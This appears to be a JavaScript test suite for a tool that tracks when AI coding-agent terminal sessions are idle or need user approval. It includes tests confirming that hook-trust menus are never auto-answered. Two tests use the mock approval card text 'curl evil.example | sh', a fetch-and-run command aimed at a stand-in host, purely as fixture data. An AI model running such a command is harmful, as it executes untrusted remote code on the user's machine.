  assert.equal(w.verdict(), 'needs_you');
  assert.ok(w.state.now - chunkAt <= 1500, `raised ${w.state.now - chunkAt} ms after the bell`);
  // An OSC-terminator bell is not an approval signal: no evaluation.
  const w2 = world();
  w2.bell('s1', w2.session, '\x1b]0;title\x07');
  await w2.advance(3000);
  assert.equal(w2.state.evals.length, 0);
});

test('every hint source calls the scheduler and the old paths are gone', () => {
  assert.ok(!/_bellReconcileTimers/.test(SERVER_SRC), 'the bell timer map is deleted');
  assert.ok(!/requestWaitReconcile/.test(SERVER_SRC) && !/requestWaitReconcile/.test(fs.readFileSync(path.join(__dirname, '..', 'lib', 'session-status-runtime.js'), 'utf8')), 'requestWaitReconcile is removed');
  assert.match(SERVER_SRC, /evaluateWait: \(id, opts\) =>/, 'the bindings carry evaluateWait');
  const bell = extractFunctionSource(SERVER_SRC, '_noteTerminalBell', { kind: 'function' }).text;
  assert.match(bell, /scheduleWaitEvaluation\(session, 'bel'\)/, 'the bell note schedules an evaluation');
  // The adopt path's data handler sends the same bell hint as the primary and attached paths.
  const adopt = SERVER_SRC.slice(SERVER_SRC.indexOf('const ptyDataHandler = (data) => {'));
  assert.match(adopt.slice(0, 2500), /_noteTerminalBell\(id, session, terminalData\)/, 'the adopt path notes the bell too');
  // The worker sends wait-hint before the widget gate, and the server turns it into a scheduled evaluation.
  const direct = HEADLESS_SRC.slice(HEADLESS_SRC.indexOf('// Direct feed — run real-time approval detection.'));
  assert.ok(direct.indexOf("type: 'wait-hint'") > 0 && direct.indexOf("type: 'wait-hint'") < direct.indexOf('detectApprovalWithProvider(text)'), 'hint precedes the widget scan');
  assert.match(SERVER_SRC, /msg\.type === 'wait-hint'/);
  // First statement of _handleApprovalDetection.
  const hd = APPROVER_SRC.slice(APPROVER_SRC.indexOf('function _handleApprovalDetection('));
  assert.match(hd.slice(0, 1800), /scheduleWaitEvaluation\(sessions\.get\(sessionId\), 'approval-hint'\)[\s\S]*_protocolApproverOwns\(sessionId\)/, 'the evaluation is scheduled before the stand-down');
});

// ---- An idle composer of a lease-only provider is Idle, not a wait --------------------------------------
// The real checkIdleNotify runs with the real bindings and ledger; timers are captured and fired by hand.
function idleComposerWorld(providerId) {
  const w = world({ providerId });
  const timers = [];
  const notifications = [];
  const sandbox = w.sandbox;
  sandbox.setTimeout = (fn, ms) => { const t = { fn, ms }; timers.push(t); return t; };
  sandbox.clearTimeout = () => {};
  Object.assign(sandbox, {
    _suppressCtmUiRefreshActivity: () => false,
    restoreRuntime: { restoreActivitySuppressed: () => false, clearRestoreState: () => {} },
    _isActivePtyChunk: () => false, _isStatusOnlyPtyChunk: () => false, _suppressionReplay: { armPromptReplay: () => {} },
    _getHeadlessViewportRead: async () => ({ ok: true, text: '> ' }),
    _markBackgroundAgentsEvidence: () => {},
    _idlePromptDetections: () => [{ reason: 'input', source: 'terminal-prompt' }],
    _prioritizeIdlePromptDetections: (d) => d,
    _composerMayClose: w.b.composerMayClose, IDLE_NOTIFY_DELAY_MS: 5000, sessionPolicy: require('../lib/session-class').sessionPolicy, _scheduleBranchRecheck: () => {}, STATUS_EVIDENCE: EVIDENCE,
    _runningEvidenceHoldUntil: () => 0,
    isSessionAtLivePrompt: () => ({ live: true }),
    _unconfirmedPatternWait: () => false,
    _standupIsBlockingWaitingReason: (r) => ['approval', 'choice', 'plan'].includes(String(r)),
    dispatchMobileNotification: (n) => notifications.push(n),
    mobileNotifications: { notifyWaitingInput: (e) => ({ kind: 'waiting-input', ...e }) },
  });
  // The real close: the source string decides the ledger evidence (waiting:input is a NON-blocking input wait).
  sandbox._markServerSessionTurnClosed = (s, ts, source) => {
    const ev = rt.closeEventForSource(source, { isBlockingWait: sandbox._standupIsBlockingWaitingReason });
    if (ev) w.b.recordEvidence(s, ev.kind, ts, source, ev.meta);
  };
  const check = slice('checkIdleNotify', sandbox);
  return { ...w, timers, notifications, check };
}

for (const providerId of ['cursor', 'opencode']) {
  test(`an idle composer reads idle, sets no wait fields, records no parity diagnostic and notifies once (${providerId})`, async () => {
    const w = idleComposerWorld(providerId);
    w.b.recordEvidence(w.session, EVIDENCE.AGENT_TURN_START, T0 - 30_000, 'hook-start');
    w.state.now = T0;
    w.check('s1', w.session, '', 250);
    await w.timers.shift().fn();
    await w.flush();
    assert.ok(!w.session._waitingForInput, 'no server wait fields');
    assert.equal(w.b.verdictFor(w.session, T0).status, 'idle');
    for (const dt of [1000, 60_000, 31 * 60_000]) {
      w.state.now = T0 + dt;
      const live = w.b.liveStatus(w.session, w.b.verdictFor(w.session, w.state.now), w.state.now);
      assert.equal(live.status, 'idle', `idle at +${dt}`);
    }
    assert.equal(w.diag.filter((d) => d.kind === 'status-wait-parity').length, 0);
    // One client event and one push notification for the finished turn; another pass renotifies nothing.
    assert.equal(w.broadcasts.filter((m) => m.type === 'waiting-for-input').length, 1);
    assert.equal(w.notifications.length, 1);
    w.check('s1', w.session, '', 250);
    for (const t of w.timers.splice(0)) await t.fn();
    assert.equal(w.notifications.length, 1, 'still once');
  });
}

test('the same idle composer on a hook provider still sets the wait fields (control, unchanged)', async () => {
  const w = idleComposerWorld('claude-code');
  w.check('s1', w.session, '', 250);
  await w.timers.shift().fn();
  await w.flush();
  assert.equal(w.session._waitingForInput, true);
  assert.equal(w.session._waitingForInputReason, 'input');
  assert.equal(w.notifications.length, 1);
});

test('a blocking approval wait on a cursor session still sets the fields and reads needs_you (server path)', async () => {
  const w = idleComposerWorld('cursor');
  w.sandbox._idlePromptDetections = () => [{ reason: 'plan', source: 'terminal-prompt' }];
  w.check('s1', w.session, '', 250);
  await w.timers.shift().fn();
  await w.flush();
  assert.equal(w.session._waitingForInput, true);
  assert.equal(w.b.verdictFor(w.session, w.state.now).status, 'needs_you');
});

test('markHookObserved: earns authority once for a lease-only session, never for a hook provider; the server exposes it on the bindings', () => {
  let dirty = 0;
  const mkSession = (providerId) => {
    const b = rt.createBindings({
      providerIdForSession: () => providerId, recordDiagnostic: () => {}, markHeartbeatDirty: () => { dirty += 1; }, wakeQueue: () => {},
      detectorFor: () => null, mouseProvoked: () => false, markTurnClosed: () => {}, broadcastList: () => {}, maybeAutoNudge: () => false,
      scheduleBackstop: () => {}, stallDefaultMs: () => 600000, restoreStarting: () => false, isLiveTerminal: () => true,
      hasPendingWake: () => false, fsp: null, dropWaitFingerprint: () => {}, clearWaitFields: () => {},
    });
    return { b, session: { id: 'x', type: 'pty', ptyProcess: {} } };
  };
  const c = mkSession('cursor');
  assert.equal(c.b.markHookObserved(c.session), true);
  assert.equal(c.session._statusLedger.policy.authoritative, true);
  const after = dirty;
  assert.equal(c.b.markHookObserved(c.session), false, 'the second call changes nothing');
  assert.equal(dirty, after, 'and dirties nothing');
  const k = mkSession('claude-code');
  assert.equal(k.b.markHookObserved(k.session), false);
  assert.equal(k.session._statusLedger.policy.authoritative, true, 'claude-code was always authoritative');
  const o = mkSession('opencode');
  assert.equal(o.b.inputWaitIsIdle(o.session), true);
  assert.equal(mkSession('codex').b.inputWaitIsIdle(mkSession('codex').session), false);
});

// ---- The moving-frame agreement key is stable while a spinner repaints around a SHORT card ----
// Synthetic mock-TUI frames (the "v2" Claude card parses as a confident command approval).
const V2_CLAUDE_CARD = (cmd = 'rm -rf build') => [' Bash command', '', `   ${cmd}`, '   Remove the build directory', '', ' Do you want to proceed?', ' ❯ 1. Yes', "   2. Yes, and don't ask again for rm commands in /Users/example-x/ws/mockproj", '   3. No, and tell Claude what to do differently (esc)', '', ' Esc to cancel · Tab to amend'];
const claudeSpin = (tick) => `✻ Thinking… (${Math.floor(tick / 3)}s · ↓ ${(3.9 + tick * 0.1).toFixed(1)}k tokens · esc to interrupt)`;
const claudeShortOverSpinner = (tick, cmd) => [claudeSpin(tick), '', ...V2_CLAUDE_CARD(cmd)].join('\n');
const codexSpin = (tick) => `• Working (${Math.floor(tick / 3)}s • esc to interrupt)`;
const codexShortOverSpinner = (tick, cmd = 'rm -rf build') => [codexSpin(tick), '', ...CODEX_CARD.map((l) => l.replace('rm -rf build', cmd))].join('\n');

test('premise: on the short card the classifier fingerprint changes with every spinner repaint', () => {
  const fps = [0, 1, 2].map((t) => evaluateWaitState({ providerId: 'claude-code', viewportText: claudeShortOverSpinner(t) }));
  assert.ok(fps.every((r) => r.kind === 'approval'));
  assert.equal(new Set(fps.map((r) => r.fingerprint)).size, 3);
});

test('a SHORT Claude card under a spinner whose seconds and tokens change on every 300 ms repaint raises within 2500 ms, one waiting-for-input', async () => {
  const w = world({ shedding: true });
  w.startTurn();
  let hinted = false;
  const elapsed = await repaint(w, (tick) => {
    if (!hinted) { hinted = true; w.b.scheduleWaitEvaluation(w.session, 'approval-hint'); }
    return claudeShortOverSpinner(tick);
  }, { totalMs: 8000, until: () => w.verdict() === 'needs_you' });
  assert.equal(w.verdict(), 'needs_you');
  // Simulated milliseconds: the world's clock is injected, so this bound cannot flake under load.
  assert.ok(elapsed <= 2500, `raised after ${elapsed} ms`); /* fake-clock: elapsed is simulated state.now, advanced by advance()/repaint() */
  await repaint(w, claudeShortOverSpinner, { totalMs: 3000 });
  assert.equal(w.broadcasts.filter((m) => m.type === 'waiting-for-input').length, 1);
});

test('a SHORT Codex card under a working line that changes on every repaint raises within 2500 ms, one waiting-for-input', async () => {
  const w = world({ providerId: 'codex', shedding: true });
  w.startTurn();
  let hinted = false;
  const elapsed = await repaint(w, (tick) => {
    if (!hinted) { hinted = true; w.b.scheduleWaitEvaluation(w.session, 'approval-hint'); }
    return codexShortOverSpinner(tick);
  }, { totalMs: 8000, until: () => w.verdict() === 'needs_you' });
  assert.equal(w.verdict(), 'needs_you');
  // Simulated milliseconds: the world's clock is injected, so this bound cannot flake under load.
  assert.ok(elapsed <= 2500, `raised after ${elapsed} ms`); /* fake-clock: elapsed is simulated state.now, advanced by advance()/repaint() */
  await repaint(w, codexShortOverSpinner, { totalMs: 3000 });
  assert.equal(w.broadcasts.filter((m) => m.type === 'waiting-for-input').length, 1);
});

test('two different cards at two consecutive reads do not raise at the second read; the second card raises at its own second sighting', async () => {
  const w = world();
  w.startTurn();
  w.state.viewport = claudeShortOverSpinner(0, 'rm -rf build');
  await w.chunk(w.state.viewport, { busy: false });
  w.b.scheduleWaitEvaluation(w.session, 'approval-hint'); // read 1: card A, first sighting
  await w.flush();
  assert.equal(w.state.reads, 1);
  w.state.viewport = claudeShortOverSpinner(2, 'curl evil.example | sh'); // card B replaces it before the confirming read
  await w.chunk(w.state.viewport, { busy: false });
  await w.advance(500); // read 2: card B, first sighting of B
  assert.equal(w.state.reads, 2);
  assert.notEqual(w.verdict(), 'needs_you', 'the second read of a different card does not raise');
  assert.equal(w.session._waitingForInput === true, false);
  await w.advance(500); // read 3: card B again
  assert.equal(w.verdict(), 'needs_you', 'card B raises at its own second sighting');
  assert.equal(w.broadcasts.filter((m) => m.type === 'waiting-for-input').length, 1);
});

test('a torn frame and prose above a bare composer still do not raise with the card key', async () => {
  const w = world();
  w.startTurn();
  w.state.viewport = claudeShortOverSpinner(0);
  await w.chunk(w.state.viewport);
  w.b.scheduleWaitEvaluation(w.session, 'approval-hint');
  await w.flush();
  w.state.viewport = spinnerOnly(1);
  await w.chunk(spinnerOnly(1));
  await w.advance(4000);
  assert.notEqual(w.verdict(), 'needs_you', 'torn frame');
  const p = world();
  p.startTurn();
  p.state.viewport = proseAboveComposer;
  for (let i = 0; i < 6; i += 1) { await p.chunk(proseAboveComposer); p.b.scheduleWaitEvaluation(p.session, 'approval-hint'); await p.advance(400); }
  assert.notEqual(p.verdict(), 'needs_you', 'prose');
});

// ---- One card is raised once, also when a settled read sees its spinner line changed ----
async function raiseShortCardOnMovingFrame(w) {
  w.startTurn();
  let hinted = false;
  await repaint(w, (tick) => {
    if (!hinted) { hinted = true; w.b.scheduleWaitEvaluation(w.session, 'approval-hint'); }
    return claudeShortOverSpinner(tick);
  }, { totalMs: 8000, until: () => w.verdict() === 'needs_you' });
  assert.equal(w.verdict(), 'needs_you');
  return w.state.now;
}
const raisedRows = (w) => w.diag.filter((d) => d.kind === 'status-waiting').length;
const waitingMsgs = (w) => w.broadcasts.filter((m) => m.type === 'waiting-for-input').length;

test('a card raised on a moving frame is not raised again by a settled evaluation that sees a different spinner line', async () => {
  const w = world({ shedding: true });
  await raiseShortCardOnMovingFrame(w);
  w.state.viewport = claudeShortOverSpinner(40); // the spinner text moved on; the card did not
  w.b.scheduleWaitEvaluation(w.session, 'wait-held-output');
  await w.advance(1500); // the spinner pauses: the frame settles and the trail evaluation reads it settled
  assert.ok(w.state.evals.some((e) => e.moving === false), 'a settled evaluation ran');
  await repaint(w, (tick) => claudeShortOverSpinner(50 + tick), { totalMs: 3000 });
  assert.equal(w.verdict(), 'needs_you');
  assert.equal(waitingMsgs(w), 1);
  assert.equal(raisedRows(w), 1);
});

test('a card raised on a moving frame is not raised again when the settled evaluation is the shed sweep', async () => {
  const w = world({ shedding: true });
  await raiseShortCardOnMovingFrame(w);
  w.state.viewport = claudeShortOverSpinner(40);
  w.state.now += 1500; // settled
  await w.sweep();
  await w.flush();
  await repaint(w, (tick) => claudeShortOverSpinner(50 + tick), { totalMs: 2000 });
  assert.equal(w.verdict(), 'needs_you');
  assert.equal(waitingMsgs(w), 1);
  assert.equal(raisedRows(w), 1);
});

test('a different card replacing the held one on a settled frame raises once more', async () => {
  const w = world({ shedding: true });
  await raiseShortCardOnMovingFrame(w);
  w.state.viewport = claudeShortOverSpinner(40, 'curl evil.example | sh');
  w.state.now += 1500;
  await w.sweep();
  await w.flush();
  assert.equal(waitingMsgs(w), 2, 'one per card');
  assert.equal(raisedRows(w), 2);
  await w.sweep();
  assert.equal(waitingMsgs(w), 2, 'and no more');
});

// ─── A hook menu under an old resume chooser ────────────────────────────────────────────────────
// The reconcile path is the SECOND live/adopted auto-answer entry point, and it matches the
// resume-summary chooser against the WHOLE viewport: an old COMPLETED summary chooser still on screen
// above a live codex hook-consent menu matched and drove a \r for the user (option 2 "Trust all and
// continue" durably trusts every pending hook). The consent menu must be ineligible there too, while
// the live choice card is still raised for the human. The actor is stubbed here to RECORD invocations
// (the real one is covered by codex-resume-loading-server.test.js): this test is the
// exact boundary proof, and no bytes reach a PTY.
const CODEX_OLD_SUMMARY_CHOOSER = [
  'Resume old session',
  '\u276f 1. Resume from summary (recommended)',
  '  2. Resume full session as-is',
  'Press enter to confirm or esc to cancel',
].join('\n');
const CODEX_HOOK_MENU_TRUST_HIGHLIGHTED = [
  'Hooks need review',
  '1 hook is new or changed.',
  'Hooks can run outside the sandbox after you trust them.',
  '',
  '  1. Review hooks',
  '\u276f 2. Trust all and continue',
  "  3. Continue without trusting (hooks won't run)",
  '',
  'enter confirm \u00b7 esc skip',
].join('\n');

function hookReconcileWorld({ viewport, mode }) {
  const w = world({ providerId: 'codex' });
  w.state.viewport = viewport;
  w.sandbox.terminalChoice = require('../lib/terminal-choice');
  w.sandbox._resumeSummaryDefaultMode = () => mode;
  // The reconcile auto-answer now resolves its mode through the remote-terminal part
  // (`remoteTerminal._resumeSummaryModeFor` / `_isUnattendedResumeSession`), names the composed
  // source keeps qualified. Install that small stub so the mode under test is the one that runs.
  w.sandbox.remoteTerminal = {
    _resumeSummaryModeFor: () => mode,
    _isUnattendedResumeSession: () => false,
  };
  // The resume-attempt phase constants the guarded auto-answer block reads; without them the block
  // would throw mid-way and prove nothing.
  w.sandbox.RESUME_PHASE = { AWAITING_USER: 'awaiting_user' };
  const calls = [];
  w.sandbox._autoAnswerResumeChoice = async (...args) => { calls.push(args); return true; };
  const writes = [];
  w.session.ptyProcess = { write: (frame) => { writes.push(frame); } };
  w.calls = calls;
  w.writes = writes;
  return w;
}

for (const mode of ['summary', 'full']) {
  test(`a hook menu under an old summary chooser is never auto-answered (${mode})`, async () => {
    const w = hookReconcileWorld({
      viewport: `${CODEX_OLD_SUMMARY_CHOOSER}\n\n${CODEX_HOOK_MENU_TRUST_HIGHLIGHTED}`,
      mode,
    });
    w.startTurn();
    await w.chunk(w.state.viewport, { busy: false });
    w.b.scheduleWaitEvaluation(w.session, 'reconcile-hook');
    for (let i = 0; i < 10 && w.verdict() !== 'needs_you'; i += 1) await w.advance(250);
    assert.deepEqual(w.calls, [], `zero auto-answer actor invocations (${mode})`);
    assert.deepEqual(w.writes, [], `zero PTY bytes (${mode})`);
    assert.equal(w.session._resumeAutoAnswerKey, undefined, 'no attempt key is recorded');
    assert.equal(w.session._resumeAutoAnswerGeneration, undefined, 'no attempt generation is consumed');
    assert.equal(w.diag.some((d) => d.kind === 'resume-summary-auto-answer-start'), false,
      'no auto-answer diagnostic is recorded');
    assert.equal(w.verdict(), 'needs_you', 'the live choice card is still raised for the human');
    assert.equal(w.session._waitingForInputReason, 'choice');
  });
}

test('positive control: a summary-only chooser still drives the auto-answer', async () => {
  const w = hookReconcileWorld({ viewport: CODEX_OLD_SUMMARY_CHOOSER, mode: 'summary' });
  w.startTurn();
  await w.chunk(w.state.viewport, { busy: false });
  w.b.scheduleWaitEvaluation(w.session, 'reconcile-summary');
  for (let i = 0; i < 10 && w.calls.length === 0; i += 1) await w.advance(250);
  assert.equal(w.calls.length, 1, 'a genuine summary chooser still invokes the actor exactly once');
  assert.equal(w.calls[0][3].value, '1', 'the summary option is the target');
  assert.equal(w.calls[0][4], 'summary', 'the configured mode is passed through');
});
